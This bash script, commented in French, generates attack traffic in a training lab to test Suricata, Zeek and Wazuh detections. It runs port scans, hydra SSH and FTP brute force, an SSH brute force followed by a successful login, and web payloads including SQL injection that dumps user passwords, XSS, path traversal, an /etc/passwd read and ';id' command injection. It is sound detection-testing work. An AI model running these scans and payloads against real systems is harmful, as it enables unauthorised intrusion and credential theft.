#!/usr/bin/env bash
# =============================================================================
# attack-tests.sh - génère le trafic d'attaque du TP1 pour valider les
#                   détections Suricata et Zeek
#
# À lancer depuis la machine attaquante du labo (ex. Kali), VERS UNE CIBLE
# DU RÉSEAU DE TP UNIQUEMENT (192.168.10.0/24). Le script refuse toute autre
# cible.
#
# Usage : sudo ./attack-tests.sh <ip_cible> [test ...]
#   Tests TP1 : icmp scan bruteforce web tools ftp telnet dns
#   Test TP2  : compromission (brute force SSH puis connexion réussie)
#   Défaut    : tous les tests
#   Ex.   : sudo ./attack-tests.sh 192.168.10.30
#           sudo ./attack-tests.sh 192.168.10.30 scan web
#
# Variables : WEB_PORT (80), SSH_USER (root), DNS_SERVER (cible)
#             SSH_TEST_USER / SSH_TEST_PASS : compte de TEST existant sur la
#             cible, pour le scénario compromission (sinon le test est ignoré)
# Outils    : nmap, curl, nc (obligatoires) ; hydra, dig, sshpass (optionnels)
#
# Attention (TP2) : la réponse active Wazuh bloque l'IP attaquante 300 s dès
# le 8e échec SSH, donc AVANT la connexion réussie du scénario compromission.
# Pour ce scénario, l'IP de cette machine (Kali 192.168.10.10) doit être dans
# <white_list> de wazuh/ossec.conf. Sans cela, la connexion et les tests
# suivants vers cette cible seront bloqués pendant 300 secondes.
#
# Ensuite, sur le capteur / manager : sudo ./check-detections.sh
# =============================================================================
set -uo pipefail

LAB_NET_REGEX='^192\.168\.10\.([0-9]{1,3})$'
TARGET="${1:-}"
shift || true
WEB_PORT="${WEB_PORT:-80}"
SSH_USER="${SSH_USER:-root}"
DNS_SERVER="${DNS_SERVER:-$TARGET}"
WEB="http://$TARGET:$WEB_PORT"

info()  { printf '\n\e[1;34m=== %s ===\e[0m\n' "$*"; }
step()  { printf '\e[1;36m  -> %s\e[0m\n' "$*"; }
warn()  { printf '\e[1;33m  [!] %s\e[0m\n' "$*"; }
die()   { printf '\e[1;31m[x] %s\e[0m\n' "$*" >&2; exit 1; }
have()  { command -v "$1" >/dev/null 2>&1; }

# --- Garde-fous --------------------------------------------------------------
[[ -n "$TARGET" ]] || die "Usage : sudo $0 <ip_cible> [test ...]"
if [[ ! "$TARGET" =~ $LAB_NET_REGEX ]] || (( BASH_REMATCH[1] > 254 )); then
  die "Cible refusée : $TARGET n'est pas dans le réseau du TP (192.168.10.0/24)"
fi
[[ $EUID -eq 0 ]] || die "Les scans SYN/XMAS/NULL/FIN nécessitent root : sudo $0 $TARGET $*"
for t in nmap curl nc; do have "$t" || die "Outil manquant : $t"; done

printf 'Cible : %s (web : %s)\n' "$TARGET" "$WEB"
read -r -p "Lancer les tests d'attaque contre cette machine du labo ? [o/N] " rep
[[ "$rep" =~ ^[oOyY]$ ]] || exit 0

http() { curl -s -o /dev/null -m 5 --path-as-is "$@" || true; }

# --- Tests -------------------------------------------------------------------
test_icmp() {
  info "ICMP (SID 1000010-1000012, Zeek TP1::Ping_Sweep)"
  step "Ping simple";                 ping -c 3 -W 1 "$TARGET" >/dev/null || true
  step "Ping de grande taille (1200 o)"; ping -c 3 -W 1 -s 1200 "$TARGET" >/dev/null || true
  step "Ping sweep 192.168.10.0/24";  nmap -sn -PE -n 192.168.10.0/24 >/dev/null
}

test_scan() {
  info "Scans de ports (SID 1000001 SYN + 1000020-1000023, Zeek TP1::Port_Scan)"
  step "Scénario S1 : nmap -sS -sV -p 1-1000"; nmap -sS -sV -n -T4 -p 1-1000 "$TARGET" >/dev/null
  step "XMAS scan";            nmap -sX -n -T4 --top-ports 100 "$TARGET" >/dev/null
  step "NULL scan";            nmap -sN -n -T4 --top-ports 100 "$TARGET" >/dev/null
  step "FIN scan";             nmap -sF -n -T4 --top-ports 100 "$TARGET" >/dev/null
  step "UDP scan (top 50)";    nmap -sU -n -T4 --top-ports 50 "$TARGET" >/dev/null
}

test_bruteforce() {
  info "Brute force (SID 1000030 SSH / 1000031 FTP / 1000033 RDP, Zeek SSH::Password_Guessing)"
  step "Connexions SSH répétées (10)"
  for _ in $(seq 10); do nc -z -w 1 "$TARGET" 22 || true; done

  if have hydra; then
    step "Hydra SSH ($SSH_USER, 10 mots de passe faux)"
    local wl; wl="$(mktemp)"
    printf '%s\n' tp1-faux-{01..10} > "$wl"
    hydra -l "$SSH_USER" -P "$wl" -t 4 -f -I "ssh://$TARGET" >/dev/null 2>&1 || true
    step "Hydra FTP (anonymous exclu, 10 mots de passe faux)"
    hydra -l tp1user -P "$wl" -t 4 -f -I "ftp://$TARGET" >/dev/null 2>&1 || true
    rm -f "$wl"
  else
    warn "hydra absent : pas de vraies tentatives de login (Zeek SSH::Password_Guessing ne sera pas déclenché)"
  fi

  step "Connexions RDP répétées (12)"
  for _ in $(seq 12); do nc -z -w 1 "$TARGET" 3389 || true; done
}

test_web() {
  info "Attaques web (SID 1000003 UNION + 1000040-1000044, Zeek HTTP::SQL_Injection_*, TP1::Web_Attack)"
  step "Scénario S3 : injection SQL UNION SELECT (x6, seuil Zeek = 5)"
  for i in $(seq 6); do http "$WEB/dvwa/vulnerabilities/sqli/?id=$i%27%20UNION%20SELECT%20user,password%20FROM%20users--%20-&Submit=Submit"; done
  step "Injection SQL OR 1=1";     http "$WEB/login.php?user=admin'%20OR%20'1'='1&pass=x"
  step "XSS";                      http "$WEB/search.php?q=%3Cscript%3Ealert(1)%3C/script%3E"
  step "Directory traversal";      http "$WEB/../../../../etc/hosts"
  step "Lecture /etc/passwd";      http "$WEB/page.php?file=/etc/passwd"
  step "Injection de commande";    http "$WEB/ping.php?host=127.0.0.1;id"
}

test_tools() {
  info "Outils d'attaque par User-Agent (SID 1000002 Nikto + 1000050-1000052, Zeek TP1::Attack_Tool_User_Agent)"
  step "Scénario S2 : Nikto"; http -A "Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:000001)" "$WEB/dvwa/"
  step "sqlmap";  http -A "sqlmap/1.8 (https://sqlmap.org)" "$WEB/index.php?id=1"
  step "Nmap NSE"; http -A "Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)" "$WEB/"
  step "Gobuster"; http -A "gobuster/3.6" "$WEB/admin/"
}

test_ftp() {
  info "FTP anonyme (SID 1000060, Zeek TP1::FTP_Anonymous_Login)"
  step "Login anonymous"
  curl -s -m 5 --user anonymous:tp1@lab.local "ftp://$TARGET/" >/dev/null || true
}

test_telnet() {
  info "Telnet (SID 1000032, Zeek TP1::Telnet_Usage si le port 23 est ouvert)"
  step "Connexion au port 23"
  nc -z -w 2 "$TARGET" 23 || warn "port 23 fermé : seul Suricata alertera (SYN)"
}

test_dns() {
  info "DNS .onion (SID 1000061, Zeek TP1::DNS_Onion_Query)"
  step "Requête tp1test.onion vers $DNS_SERVER"
  if have dig; then
    dig +time=1 +tries=1 @"$DNS_SERVER" tp1test.onion >/dev/null || true
  else
    nslookup -timeout=1 tp1test.onion "$DNS_SERVER" >/dev/null 2>&1 || true
  fi
}

test_compromission() {
  info "TP2 - Compromission : brute force SSH puis connexion réussie (Wazuh 100103 -> 100104)"
  if [[ -z "${SSH_TEST_USER:-}" || -z "${SSH_TEST_PASS:-}" ]]; then
    warn "SSH_TEST_USER / SSH_TEST_PASS non définis : test ignoré"
    warn "  ex. : sudo SSH_TEST_USER=student SSH_TEST_PASS='...' $0 $TARGET compromission"
    return 0
  fi
  have sshpass || { warn "sshpass absent (sudo apt install sshpass) : test ignoré"; return 0; }

  local ssh_opts=(-o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null
                  -o PreferredAuthentications=password -o PubkeyAuthentication=no
                  -o NumberOfPasswordPrompts=1 -o ConnectTimeout=5 -o LogLevel=ERROR)
  step "10 échecs d'authentification pour $SSH_TEST_USER"
  for i in $(seq -w 10); do
    sshpass -p "tp2-faux-$i" ssh "${ssh_opts[@]}" "$SSH_TEST_USER@$TARGET" true 2>/dev/null || true
  done
  step "Connexion avec le bon mot de passe"
  if SSHPASS="$SSH_TEST_PASS" sshpass -e ssh "${ssh_opts[@]}" "$SSH_TEST_USER@$TARGET" \
       'echo "connecté sur $(hostname)"' 2>/dev/null; then
    :
  else
    warn "Connexion refusée : IP bloquée par la réponse active Wazuh (ajouter cette IP"
    warn "  dans <white_list> de wazuh/ossec.conf) ou identifiants incorrects"
  fi
}

# --- Lancement ---------------------------------------------------------------
TESTS=("$@")
# compromission en premier : il compte sur un historique d'échecs propre
[[ ${#TESTS[@]} -gt 0 ]] || TESTS=(compromission icmp scan bruteforce web tools ftp telnet dns)

START="$(date '+%Y-%m-%d %H:%M:%S')"
for t in "${TESTS[@]}"; do
  case "$t" in
    icmp|scan|bruteforce|web|tools|ftp|telnet|dns|compromission) "test_$t" ;;
    *) die "Test inconnu : $t" ;;
  esac
done

printf '\n\e[1;32m[+] Tests terminés (début : %s).\e[0m\n' "$START"
printf '    Sur le capteur, attendre ~1 min puis : sudo ./scripts/check-detections.sh\n'
